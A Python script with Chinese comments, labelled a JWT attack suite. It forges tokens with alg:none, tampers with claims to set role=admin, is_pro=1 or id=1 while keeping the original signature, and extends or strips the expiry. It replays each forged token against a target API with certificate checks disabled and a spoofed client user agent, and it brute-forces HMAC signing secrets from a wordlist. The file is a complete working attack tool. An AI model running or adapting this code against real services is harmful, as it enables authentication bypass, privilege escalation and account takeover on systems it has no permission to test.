# -*- coding: utf-8 -*-
"""
JWT 攻击套件
用法:
  # 标准攻击面测试（alg:none / 篡改 / exp延长）
  python jwt_attack.py --token <jwt> --api https://target.com/api/user/info
  # 爆破 HMAC secret
  python jwt_attack.py --token <jwt> --crack-secret --wordlist words.txt
  # 打印 payload
  python jwt_attack.py --token <jwt> --decode
"""
import argparse, base64, json, hmac, hashlib, urllib.request, urllib.error, ssl, sys, time
try:
    sys.stdout.reconfigure(encoding='utf-8', errors='replace')
except Exception:
    pass

def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
def b64d(s): return base64.urlsafe_b64decode(s + '=' * ((4 - len(s) % 4) % 4))

def decode(token):
    h, p, s = token.split('.')
    return json.loads(b64d(h)), json.loads(b64d(p)), s, h+'.'+p

def call(url, token, timeout=12):
    ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
    # 两种认证写法都试
    for label, hv in [('裸', token), ('Bearer', 'Bearer '+token)]:
        req = urllib.request.Request(url, headers={'Authorization': hv, 'User-Agent':'Dart/3.1 (dart:io)'})
        try:
            resp = urllib.request.urlopen(req, timeout=timeout, context=ctx)
            return label, resp.status, resp.read()[:200].decode('utf-8','replace')
        except urllib.error.HTTPError as e:
            r = e.read()[:200].decode('utf-8','replace')
        except Exception as e:
            r = str(e)
        time.sleep(0.2)
    return label, -1, r

def attacks(token, api):
    h, p, s = token.split('.')
    ph = json.loads(b64d(p))
    print(f'原始 payload: {ph}')
    print('\n=== 攻击面测试 ===')
    tests = []
    # alg:none
    tests.append(('alg:none', b64u(json.dumps({'alg':'none','typ':'JWT'}).encode())+'.'+b64u(json.dumps(ph).encode())+'.'))
    # 篡改 payload 保留原签名
    for field, val in [('is_pro',1),('role','admin'),('admin',True),('id',1),('user_id',1)]:
        if field in ph or field in ('is_pro','role','admin','user_id'):
            ph2 = dict(ph); ph2[field] = val
            tests.append((f'篡改 {field}={val}', h+'.'+b64u(json.dumps(ph2).encode())+'.'+s))
    # 延长 exp
    ph3 = dict(ph); ph3['exp'] = 2000000000
    tests.append(('延长 exp', h+'.'+b64u(json.dumps(ph3).encode())+'.'+s))
    # 清空 exp
    ph4 = dict(ph); ph4.pop('exp', None)
    tests.append(('移除 exp', h+'.'+b64u(json.dumps(ph4).encode())+'.'+s))

    for name, tok in tests:
        if not api:
            print(f'  {name:24} -> (未给 --api，跳过请求) token={tok[:60]}...')
            continue
        label, code, body = call(api, tok)
        hit = '*** 可能绕过 ***' if code in (200,201) else ''
        print(f'  {name:24} -> HTTP {code} [{label}] {body[:100]} {hit}')

def crack(token, wordlist):
    h, p, s = token.split('.')
    signing = (h+'.'+p).encode()
    target = b64d(s)
    print(f'目标签名={target.hex()}')
    cnt = 0
    with open(wordlist, 'r', encoding='utf-8', errors='ignore') as f:
        for line in f:
            w = line.strip()
            if not w: continue
            for cand in (w.encode(),):
                if hmac.new(cand, signing, hashlib.sha256).digest() == target:
                    print(f'*** SECRET FOUND: {w!r} ***'); return w
                # md5/sha256 派生
                if hmac.new(hashlib.md5(cand).digest(), signing, hashlib.sha256).digest() == target:
                    print(f'*** SECRET = md5({w!r}) ***'); return w
            cnt += 1
            if cnt % 10000 == 0: print(f'  已试 {cnt}...')
    print(f'未命中（共试 {cnt} 个）'); return None

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--token', required=True)
    ap.add_argument('--api', default='', help='用于验证攻击的鉴权接口')
    ap.add_argument('--decode', action='store_true')
    ap.add_argument('--crack-secret', action='store_true')
    ap.add_argument('--wordlist', default='words.txt')
    a = ap.parse_args()
    if a.decode:
        h, p, s, si = decode(a.token)
        print('header :', json.dumps(h, ensure_ascii=False))
        print('payload:', json.dumps(p, ensure_ascii=False))
        print('signature:', s)
        return
    if a.crack_secret:
        crack(a.token, a.wordlist)
    else:
        attacks(a.token, a.api)

if __name__ == '__main__':
    main()
